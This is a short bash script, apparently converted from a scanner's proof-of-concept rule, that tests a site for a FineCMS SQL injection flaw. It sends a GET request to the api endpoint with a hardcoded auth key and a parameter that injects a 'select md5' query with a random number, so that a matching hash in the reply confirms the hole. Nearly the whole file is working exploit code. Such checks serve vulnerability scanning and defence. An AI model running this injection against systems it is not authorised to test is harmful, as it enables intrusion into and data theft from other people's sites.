#!/bin/bash
# Converted from pocs\finecms-sqli.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?c=api&m=data2&auth=582f27d140497a9d8f048ca085b111df&param=action=sql%20sql=%27select%20md5($rand)%27"
